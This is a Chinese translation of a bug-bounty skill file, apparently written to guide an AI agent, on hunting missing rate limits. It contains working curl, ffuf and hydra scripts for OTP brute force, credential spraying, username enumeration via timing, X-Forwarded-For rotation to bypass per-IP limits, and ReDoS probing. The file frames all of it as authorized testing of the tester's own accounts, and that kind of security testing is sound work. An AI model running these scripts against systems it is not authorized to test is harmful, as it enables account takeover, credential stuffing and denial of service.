---
name: hunt-brute-force
description: "Hunt Missing/Weak Rate Limiting — login brute force, OTP/2FA brute force (10^6 keyspace), password-reset-token brute, credential stuffing, username/email enumeration via error-string / status-code / timing differences, weak password policy, missing CAPTCHA (CAPTCHA token replay / single-use / concurrency-window bypass specifics → hunt-captcha-bypass), IP-based rate-limit bypass via X-Forwarded-For and friends, ReDoS. Distinguishes hard lockout vs soft IP-throttle vs CAPTCHA-injection vs silent shadow-throttling (avoids false-negative 'no rate limit' conclusions). Medium to Critical depending on what the brute reaches (OTP→ATO = Critical)."
sources: public_research
report_count: 6
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-brute-force/SKILL.md](../../../../skills/hunt-brute-force/SKILL.md)

# HUNT-BRUTE-FORCE — 速率限制 / 暴力破解 / 枚举

> 依据说明：本技能基于已公开的技术类别构建，而不是一组精选的具名
> HackerOne 报告。`report_count` 故意设为 `0`——不要引用你无法
> 核实的精确赏金或报告 ID。对于有充分公开记录的案例（例如 Laxman Muthiyah
> 的 Instagram 密码重置 OTP 竞态/轮换研究，2019–2021），下文将其作为*技术参考*
> 提及，而非赏金声明。

## 高价值目标

OTP 暴力破解（6 位 = 1,000,000 种组合）且没有有效速率限制 = 严重级别的 ATO 绕过。

**价值最高的利用链：**

- **OTP / 2FA 暴力破解 → MFA 绕过 → ATO**——`/verify-otp` 上没有有效速率限制，完整 000000–999999 键空间可达
- **密码重置 token 暴力破解**——短/可预测/不过期的 token + 无速率限制 → ATO（Instagram 2019 案例结合了 6 位重置码、按请求来源无速率限制，以及 IP 轮换，使 10^6 变得可行）
- **用户名/邮箱枚举 → 定向撞库**——通过响应字符串、状态码或时序区分有效/无效，然后用泄露语料库进行喷洒
- **优惠券 / 礼品卡 / 推荐码暴力破解**——验证码校验无速率限制 → 财务影响
- **ReDoS**——攻击者控制的输入命中灾难性回溯正则 → CPU 耗尽 → DoS

---

## 自主测试优先级

**在你的轮次预算内工作——优先考虑信号而不是数量。**

你无法在自动化测试中暴力枚举数百万种组合。聚焦两件事：(1) 用最可能的候选凭据进行喷洒，(2) 检测速率限制是否存在。

**策略：**

1. 识别登录端点和预期的参数名（username/email、password）。
2. 尝试符合目标语境的可能弱口令/默认凭据——应用技术栈的默认管理员凭据、测试环境中的简单密码、应用中其他地方可见的凭据（例如个人资料中暴露的用户名、文档中的默认密码）。
3. 3–5 次失败尝试后，检查速率限制信号（429 状态码、“too many attempts”消息、出现 CAPTCHA、账户锁定消息）。这些都不出现 = 速率限制缺失 = 漏洞。
4. 传统登录表单使用 form-encoding，REST API 登录端点使用 JSON。

**要视为成功的信号：**

- 响应体或 Set-Cookie 响应头中出现会话 token 或 JWT
- 重定向到已认证的仪表盘
- 响应体与登录失败基线不同

**用户名枚举（独立发现项）：** 尝试一个已知有效的用户名与一个随机用户名。如果错误消息不同（“Wrong password” vs “User not found”）或响应时间不同 → 用户名枚举漏洞，即使没有成功登录。

---

## 关键：四种速率限制状态——不要混为一谈

返回 `200`/`401` 而没有 `429` 并**不**意味着“没有速率限制”。只检查 `429`/锁定的
速率限制技能会产生假阴性。在得出结论之前先对防御分类：发送约 50 次请求的突发，
观察*完整*响应（状态码、响应体、响应头、延迟以及下游是否成功）：

| 状态             | 信号                                                                                          | 暴力破解仍然可行？                                                                  |
| ---------------- | --------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------- |
| **硬账户锁定**   | N 次失败后账户被禁用；之后*正确*凭据也会失败                                                  | 否（但锁定本身可以是 DoS 发现项）                                                   |
| **软 IP 限流**   | 仅基于来源 IP 的 `429` / 延迟递增                                                             | 是——通过请求头/IP 轮换绕过（阶段 4）                                                |
| **CAPTCHA 注入** | 返回 `200` 但在 N 次后响应体切换为 CAPTCHA 挑战                                               | 可能——检查验证端点是否在服务端强制执行，或 API 路径是否跳过它                       |
| **静默影子限流** | 每个请求都返回 `200`/`401`，但提交被*丢弃*——真正正确的 OTP/密码不再被接受，或响应变成固定模板 | **这就是陷阱。** 朴素的循环看到“全是 200，没有 429”就报告“没有速率限制”——这是错的。 |

**影子限流检测器**——在已知位置注入一个已知正确的值，并确认在负载下它仍然有效：

```bash
# Seed: position 500 in the brute set is the REAL OTP for your own test account.
# If the loop reaches 500 and the correct code no longer authenticates,
# the endpoint is silently throttling/dropping — NOT unprotected.
KNOWN_GOOD="123456"   # the actual current OTP for YOUR test account
for n in $(seq 0 600); do
  CODE=$([ "$n" = "500" ] && echo "$KNOWN_GOOD" || printf "%06d" "$n")
  CODE_RESP=$(curl -s -o /tmp/bf_body -w "%{http_code} %{time_total}" \
    -X POST "https://$TARGET/api/verify-otp" \
    -H "Content-Type: application/json" -H "Cookie: $SESSION_COOKIE" \
    -d "{\"otp\":\"$CODE\"}")
  echo "$n $CODE $CODE_RESP $(wc -c </tmp/bf_body)"
done
# Three columns to watch: status, time_total, body size.
# Rising time_total or a body-size change with status unchanged = shadow throttle.
```

---

## 逐步挖掘方法论

### 阶段 1——登录速率限制测试（做分类，而不只是数 429）

```bash
# Send a burst and log status + latency + body length for EACH attempt.
for i in $(seq 1 50); do
  read CODE TIME < <(curl -s -o /tmp/bf_l -w "%{http_code} %{time_total}\n" \
    -X POST "https://$TARGET/api/login" \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"test@$TARGET\",\"password\":\"wrong$i\"}")
  echo "Attempt $i: status=$CODE time=${TIME}s len=$(wc -c </tmp/bf_l)"
  sleep 0.1
done
# Then CLASSIFY against the 4-state table above. Watch for:
#   - status flips to 429 / 403  → soft throttle or lockout
#   - body grows / CAPTCHA token appears → CAPTCHA injection
#   - latency climbs while status stays 401 → shadow throttle
#   - genuinely nothing changes across all 50 → candidate "no rate limit" (confirm w/ Phase 2 seed)
```

### 阶段 2——OTP / 2FA 暴力破解

```bash
# PRE-REQUISITE: a valid session that is pending OTP verification (your own test account).
SESSION_COOKIE="pre-auth-session-after-first-factor"

# ---- 2a. PoC probe: send 101 codes (seq 0..100 is INCLUSIVE = 101 values) ----
# This ONLY proves the endpoint accepts repeated attempts without 429/lockout.
# It does NOT prove the full 10^6 keyspace is brute-forcible — see 2b.
for CODE in $(seq -f "%06g" 0 100); do
  RESP=$(curl -s -X POST "https://$TARGET/api/verify-otp" \
    -H "Content-Type: application/json" -H "Cookie: $SESSION_COOKIE" \
    -d "{\"otp\":\"$CODE\"}" -o /dev/null -w "%{http_code}")
  echo "$CODE: $RESP"
  [ "$RESP" = "429" ] && { echo "Rate limit at $CODE"; break; }
done
# 101 attempts with no 429/lockout → endpoint is a candidate. NOW run the shadow-throttle
# seed test (above) before claiming "no rate limit". A clean probe is necessary, not sufficient.

# ---- 2b. Full-keyspace impact proof (only with explicit authorization + your own account) ----
# Severity rests on 10^6 being REACHABLE, not on 101 codes. Demonstrate tractability:
#   - keyspace = 10^6 ; observed throughput from 2a (req/s) ; expected hit at ~half keyspace.
#   - e.g. 50 req/s sustained → ~10^6 / 50 ≈ 5.5 hours worst case, ~2.8h expected. That IS the impact.
#   - If a code rotates every T seconds, the real bound is (req/s * T) attempts per window.
#     Brute is only viable if (throughput * code_lifetime) approaches the keyspace, OR if the
#     code does NOT rotate / reset is unlimited (the Instagram-2019 class).
# Report the math; do NOT actually exhaust 10^6 against a third party.
```

### 阶段 3——用户名 / 邮箱枚举（字符串、状态码与时序）

```bash
VALID_USER="known-user@$TARGET"
INVALID_USER="definitely-not-real-xyz123@$TARGET"

# String + status diff
for U in "$VALID_USER" "$INVALID_USER"; do
  curl -s -o /tmp/bf_e -w "[$U] status=%{http_code} time=%{time_total}s len=%{size_download}\n" \
    -X POST "https://$TARGET/api/login" -H "Content-Type: application/json" \
    -d "{\"email\":\"$U\",\"password\":\"wrongpassword\"}"
done
diff <(curl -s -X POST "https://$TARGET/api/login" -H 'Content-Type: application/json' \
        -d "{\"email\":\"$VALID_USER\",\"password\":\"wrong\"}") \
     <(curl -s -X POST "https://$TARGET/api/login" -H 'Content-Type: application/json' \
        -d "{\"email\":\"$INVALID_USER\",\"password\":\"wrong\"}")
# Different message/status/len → enumeration.

# Timing oracle (valid users hash the password, invalid users short-circuit → measurable delta).
# Sample MANY times and compare medians — a single request is noise, not signal.
echo "VALID timings:";   for i in $(seq 1 30); do curl -s -o /dev/null -w "%{time_total}\n" \
  -X POST "https://$TARGET/api/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$VALID_USER\",\"password\":\"wrong\"}"; done | sort -n | awk '{a[NR]=$1}END{print a[int(NR/2)]}'
echo "INVALID timings:"; for i in $(seq 1 30); do curl -s -o /dev/null -w "%{time_total}\n" \
  -X POST "https://$TARGET/api/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$INVALID_USER\",\"password\":\"wrong\"}"; done | sort -n | awk '{a[NR]=$1}END{print a[int(NR/2)]}'
# A reproducible median delta (e.g. valid ~180ms vs invalid ~40ms) is a timing-based enum finding.

# Reset + registration enumeration
curl -s -X POST "https://$TARGET/forgot-password" -d "email=$VALID_USER"   | grep -i "sent\|exist\|not found\|registered"
curl -s -X POST "https://$TARGET/forgot-password" -d "email=$INVALID_USER" | grep -i "sent\|exist\|not found\|registered"
curl -s -X POST "https://$TARGET/api/register"   -d "email=$VALID_USER"    | grep -i "exist\|taken\|already"
```

### 阶段 3b——无速率限制的注册（批量创建账户）

未限速的注册端点本身就是一个滥用发现项，而不只是枚举预言机：对 `*/signup`/`*/register` 发起突发（每个请求轮换邮箱和来源），确认实际创建了 N 个账户且没有 429/CAPTCHA/锁定 → 自动化批量创建账户（垃圾信息、促销/推荐滥用、资源耗尽）。单独为低危–中危；当串接到付费/受限资源时更高。已公开：reports/2915502。

### 阶段 4——IP / 来源轮换绕过

```bash
# Per-IP limits are bypassable when the app trusts a client-controlled source header.
# Rotate the header EVERY request; if the 429 you hit in Phase 1 disappears → broken limit.
HEADERS=( "X-Forwarded-For" "X-Real-IP" "X-Originating-IP" "X-Client-IP" \
          "X-Remote-IP" "X-Forwarded" "Forwarded-For" "CF-Connecting-IP" "True-Client-IP" )
for i in $(seq 1 60); do
  RAND_IP="$(shuf -i 1-254 -n1).$(shuf -i 1-254 -n1).$(shuf -i 1-254 -n1).$(shuf -i 1-254 -n1)"
  ARGS=(); for h in "${HEADERS[@]}"; do ARGS+=(-H "$h: $RAND_IP"); done
  RESP=$(curl -s "${ARGS[@]}" -X POST "https://$TARGET/api/login" \
    -H "Content-Type: application/json" \
    -d "{\"email\":\"test@$TARGET\",\"password\":\"wrong$i\"}" -o /dev/null -w "%{http_code}")
  echo "Attempt $i (IP $RAND_IP): $RESP"
done
# Also try: multiple comma-joined XFF values ("1.2.3.4, 5.6.7.8"), and appending your real IP
# AFTER a spoofed one — some parsers take first, some last.
# CONFIRM the bypass: re-run Phase 1 WITHOUT rotation to show the 429 returns. The delta is the proof.
```

### 阶段 5——Token 熵（实测，不要靠目测）

```bash
# Collect reset/session/OTP tokens for YOUR OWN test account, then quantify entropy.
for i in $(seq 1 20); do
  curl -s -X POST "https://$TARGET/forgot-password" -d "email=your-test@email.com"
  # Extract token from the email/link and append to tokens.txt
  sleep 2
done

# 1) Shannon entropy / compressibility — low entropy = predictable:
ent tokens.txt 2>/dev/null || \
  python3 -c "import sys,math,collections;d=open('tokens.txt').read();c=collections.Counter(d);n=len(d);\
print('bits/char =', -sum(v/n*math.log2(v/n) for v in c.values()))"

# 2) If tokens are hex/base64, decode and look for structure (timestamp, counter, PID):
while read t; do echo -n "$t -> "; echo -n "$t" | xxd -r -p 2>/dev/null | xxd | head -1; done < tokens.txt

# 3) Sequential / time-correlated test — sort and diff consecutive numeric tokens:
sort -n tokens.txt | awk 'NR>1{print $1-prev} {prev=$1}'   # constant/small delta = counter-based

# 4) DEFINITIVE tool: pipe ~10k tokens through Burp Sequencer (Live capture on the reset
#    response) — it runs FIPS/NIST randomness tests and reports effective bits of entropy.
#    < ~64 effective bits on a security token is a finding; the brute-window math follows.
```

### 阶段 6——ReDoS 检测

```bash
# Hit input-validation / search endpoints with catastrophic-backtracking payloads.
# Classic evil-regex triggers (nested quantifier / overlapping alternation):
for LEN in 5 10 15 20 25 30; do
  INPUT=$(python3 -c "print('a'*$LEN + '!')")              # for (a+)+$  /  (a|a)*$ style regex
  T=$(curl -s -o /dev/null -w "%{time_total}" "https://$TARGET/search?q=$INPUT")
  echo "len=$LEN -> ${T}s"
done
# Other payload shapes to try by field: email regex → "a@"+"a"*N ; URL regex → "http://"+"a"*N
# DOUBLING latency per +5 chars (super-linear) = ReDoS. Linear growth = just a slow endpoint, NOT a bug.
# Confirm with a control: send the same byte-length of a BENIGN string; if it returns fast, the
# blow-up is regex-driven, not size-driven.
```

---

## 自动化

```bash
# ---- ffuf: OTP brute ----
# PoC probe (101 codes) — proves acceptance, NOT full keyspace. Note the inclusive seq.
ffuf -u "https://$TARGET/api/verify-otp" -X POST \
  -H "Content-Type: application/json" -H "Cookie: session=SESSION" \
  -d '{"otp": "FUZZ"}' \
  -w <(seq -f "%06g" 0 100) \
  -mc all -ac \
  -rate 50            # cap throughput so YOU can read the rate-limit response, not DoS the target

# FULL keyspace (authorized + your own account only) — generate all 10^6 codes:
#   seq -f "%06g" 0 999999 > /tmp/otp_full.txt   (then -w /tmp/otp_full.txt)
# Use -mc all + -ac so ffuf auto-calibrates and you SEE 429/403/CAPTCHA responses instead of
# filtering them out. -mc 200 alone hides throttling — never brute with -mc 200 only.
# Add -p 0.1 jitter and watch the Errors/RateLimited counters; stop if the success oracle stops firing.

# ---- hydra: login spray ----
hydra -l admin@target.com -P ~/wordlists/top-1000.txt "$TARGET" \
  http-post-form "/api/login:email=^USER^&password=^PASS^:Invalid" -t 4

# ---- nuclei: rate-limit / default-cred templates ----
nuclei -u "https://$TARGET" -t http/fuzzing/ -t http/default-logins/ -severity medium,high,critical
```

---

## 利用链表

| 发现项                                 | 可串接至                        | 影响      |
| -------------------------------------- | ------------------------------- | --------- |
| OTP 上无有效速率限制（完整 10^6 可达） | MFA 绕过 → ATO                  | 严重      |
| 密码重置码暴力破解 + IP 轮换           | 重置 → ATO（Instagram-2019 类） | 严重      |
| 登录无速率限制 + 枚举                  | 使用泄露语料库撞库              | 高危      |
| 通过 X-Forwarded-For 等绕过 IP 限制    | 应用上所有按 IP 的限制被击破    | 高危      |
| 可预测 / 低熵的重置 token              | 在有效窗口内猜中 token → ATO    | 高危      |
| 公共输入字段上的 ReDoS                 | 单请求 CPU 耗尽 → DoS           | 中危–高危 |
| 攻击者可触发的硬锁定                   | 定向账户 DoS（锁定受害者）      | 中危      |

---

## 验证——误报纪律

在撰写报告之前，每项都必须满足：

- **OTP/登录“无速率限制”**：已对照全部四种状态确认——不只是缺少 `429`。
  影子限流种子测试通过（已知正确值在突发负载下仍能认证）。
  监控了延迟和响应体大小，而不仅仅是状态码。
- **完整键空间断言**：严重性由*可达性计算*（吞吐量 × 代码生命周期
  对比 10^6）来证明，而不是由 101 次代码探测证明。在报告中写明这些数字。
- **枚举**：差异在 ≥20 个样本上可复现，并且是*服务器状态*差异
  （有效用户 vs 无效用户），而不是服务器策略产物（例如通用的“如果该邮箱存在，我们已发送……”
  消息**不是**枚举）。对于时序，比较多份样本的中位数，绝不要用单次请求。
- **IP 轮换绕过**：通过关闭轮换并展示 `429` 重新出现来证明。差异本身
  就是证据；单次快速运行不构成证明。
- **Token 熵**：由实际测量支撑（Burp Sequencer 有效位数、`ent`，或
  已证明的计数器/时间戳结构），而不是“看起来很短的”。
- **ReDoS**：超线性（倍增）延迟增长，并配有良性对照比较；线性增长 ≠ ReDoS。
- **范围/影响**：你是否达成了真实结果（已认证会话、泄露账户列表、DoS）？
  没有可达影响的速率限制缺口是信息级，而不是中危。

**严重性：**

- OTP/MFA/重置码的有效暴力破解 → 已证明的 ATO 路径：**严重**
- 登录无速率限制 + 可用的撞库/IP 绕过：**高危**
- 可预测的安全 token（实测低熵）：**高危**
- 仅用户名/邮箱枚举：**低危–中危**
- 可复现且造成明显服务器延迟的 ReDoS：**中危–高危**
- 攻击者可触发的硬锁定（账户 DoS）：**中危**
